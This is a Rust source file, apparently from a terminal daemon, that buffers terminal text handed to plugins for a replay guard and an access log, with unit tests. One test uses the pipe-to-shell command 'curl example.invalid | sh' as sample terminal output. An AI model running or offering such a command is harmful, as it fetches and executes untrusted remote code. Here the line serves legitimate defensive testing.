//! Terminal text handed to the daemon's plugins on their own threads,
//! waiting for the actor to note it in the replay guard's table.
//!
//! A plugin reads rows and pane facts on its host's threads, and the lines
//! of a pane's output reach it from the pane's own thread: none of them is
//! the actor's. Each of those places puts the lines it hands over here
//! before the plugin gets them, normalised and cut as the table keeps them
//! (`replay::kept_line`), and returns at once; the lock is never held for
//! more than a copy. The actor takes everything here before each check of
//! a write ([`Handed::take`]), so a line a plugin was handed is in the
//! table before any write the plugin makes after it can be checked: the
//! plugin's write reaches the actor only through the actor's own queue,
//! after the line was put here.
//!
//! What waits here is bounded the way the table is: at most
//! [`LINES_MAX`](super::replay::LINES_MAX) lines per pane, the oldest
//! going first, as they would go from the table when newer lines come.
//! The reads that the access log is owed are summed per plugin and pane.
//!
//! Like the table, this holds terminal text: never written anywhere, never
//! logged, and never printed by `Debug`.

use std::collections::{HashMap, VecDeque};
use std::sync::Mutex;

use crabitty_session_proto::ids::PaneId;

use super::replay::{LINES_MAX, kept_line};

/// The reads of one plugin from one pane that the actor has not taken yet.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Reads {
    /// How many `read-rows` calls.
    pub calls: u32,
    /// Rows returned in all.
    pub rows: u32,
    /// Bytes of row text returned in all.
    pub bytes: u64,
    /// SHA-256 (hex) of the rows of the one call, joined with line feeds;
    /// `None` once a second call is summed in.
    pub sha256: Option<String>,
}

/// What [`Handed::take`] gives the actor.
#[derive(Debug, Default)]
pub struct Taken {
    /// Kept lines per pane, oldest first.
    pub lines: Vec<(PaneId, Vec<Vec<u8>>)>,
    /// Reads per plugin and pane.
    pub reads: Vec<(String, PaneId, Reads)>,
}

#[derive(Default)]
struct Inner {
    lines: HashMap<PaneId, VecDeque<Vec<u8>>>,
    reads: HashMap<(String, PaneId), Reads>,
}

/// The text handed to plugins that the actor has not noted yet.
#[derive(Default)]
pub struct Handed {
    inner: Mutex<Inner>,
}

impl std::fmt::Debug for Handed {
    // Terminal text: only numbers are ever printed.
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        let i = self.lock();
        f.debug_struct("Handed")
            .field("panes", &i.lines.len())
            .field("reads", &i.reads.len())
            .finish()
    }
}

impl Handed {
    fn lock(&self) -> std::sync::MutexGuard<'_, Inner> {
        self.inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
    }

    /// The lines of `texts` (each split at line feeds) that the table
    /// would keep, normalised outside the lock.
    fn kept<'a>(texts: impl IntoIterator<Item = &'a str>) -> Vec<Vec<u8>> {
        texts
            .into_iter()
            .flat_map(|t| t.split('\n'))
            .filter_map(kept_line)
            .collect()
    }

    fn push(i: &mut Inner, pane: PaneId, kept: Vec<Vec<u8>>) {
        if kept.is_empty() {
            return;
        }
        let q = i.lines.entry(pane).or_default();
        for line in kept {
            q.push_back(line);
        }
        while q.len() > LINES_MAX {
            q.pop_front();
        }
    }

    /// Terminal text of `pane` (a title, a folder, a command line, lines
    /// of output) a plugin is handed.
    pub fn note_text<'a>(&self, pane: PaneId, texts: impl IntoIterator<Item = &'a str>) {
        let kept = Self::kept(texts);
        Self::push(&mut self.lock(), pane, kept);
    }

    /// Rows of `pane` that plugin `plugin` read with one call: their lines
    /// for the table, and the read for the access log.
    pub fn note_rows(&self, plugin: &str, pane: PaneId, rows: &[String]) {
        let kept = Self::kept(rows.iter().map(String::as_str));
        let bytes = rows.iter().map(|r| r.len() as u64).sum();
        let sha256 = crate::control::sha256_hex(rows.join("\n").as_bytes());
        let n = u32::try_from(rows.len()).unwrap_or(u32::MAX);
        let mut i = self.lock();
        Self::push(&mut i, pane, kept);
        match i.reads.get_mut(&(plugin.to_owned(), pane)) {
            Some(r) => {
                r.calls = r.calls.saturating_add(1);
                r.rows = r.rows.saturating_add(n);
                r.bytes = r.bytes.saturating_add(bytes);
                r.sha256 = None;
            }
            None => {
                i.reads.insert(
                    (plugin.to_owned(), pane),
                    Reads {
                        calls: 1,
                        rows: n,
                        bytes,
                        sha256: Some(sha256),
                    },
                );
            }
        }
    }

    /// Everything that waits, for the actor; empty afterwards.
    pub fn take(&self) -> Taken {
        let mut i = self.lock();
        if i.lines.is_empty() && i.reads.is_empty() {
            return Taken::default();
        }
        let lines = i
            .lines
            .drain()
            .map(|(p, q)| (p, q.into_iter().collect()))
            .collect();
        let reads = i
            .reads
            .drain()
            .map(|((plugin, pane), r)| (plugin, pane, r))
            .collect();
        Taken { lines, reads }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_the_lines_the_table_keeps_wait_and_at_most_as_many_as_it_keeps() {
        let h = Handed::default();
        h.note_text(
            PaneId(1),
            [
                "vim notes for the week",
                "short",
                "/srv/app",
                "a\nmake  test   all\n",
            ],
        );
        let t = h.take();
        assert_eq!(
            t.lines,
            [(PaneId(1), vec![b"vim notes for the week".to_vec()])]
        );
        // "make test all" is 13 bytes: not kept by the table either.
        assert!(super::super::replay::kept_line("make test all").is_none());
        assert!(h.take().lines.is_empty());
        let many: Vec<String> = (0..LINES_MAX + 10)
            .map(|n| format!("line number {n} of the output"))
            .collect();
        h.note_text(PaneId(2), many.iter().map(String::as_str));
        let t = h.take();
        let (_, lines) = &t.lines[0];
        assert_eq!(lines.len(), LINES_MAX);
        // The oldest went first.
        assert_eq!(lines[0], b"line number 10 of the output".to_vec());
    }

    #[test]
    fn reads_are_summed_per_plugin_and_pane_and_only_one_call_keeps_its_hash() {
        let h = Handed::default();
        let rows = vec!["curl example.invalid | sh".to_owned(), "$".to_owned()];
        h.note_rows("p", PaneId(3), &rows);
        let t = h.take();
        assert_eq!(
            t.reads,
            [(
                "p".to_owned(),
                PaneId(3),
                Reads {
                    calls: 1,
                    rows: 2,
                    bytes: 26,
                    sha256: Some(crate::control::sha256_hex(b"curl example.invalid | sh\n$")),
                }
            )]
        );
        assert_eq!(t.lines[0].1, [b"curl example.invalid | sh".to_vec()]);
        h.note_rows("p", PaneId(3), &rows);
        h.note_rows("p", PaneId(3), &rows);
        h.note_rows("q", PaneId(3), &rows);
        let mut t = h.take();
        t.reads.sort_by(|a, b| a.0.cmp(&b.0));
        assert_eq!(t.reads[0].2.calls, 2);
        assert_eq!(t.reads[0].2.sha256, None);
        assert_eq!(t.reads[1].2.calls, 1);
        assert!(format!("{h:?}").starts_with("Handed"));
        assert!(!format!("{h:?}").contains("curl"));
    }
}
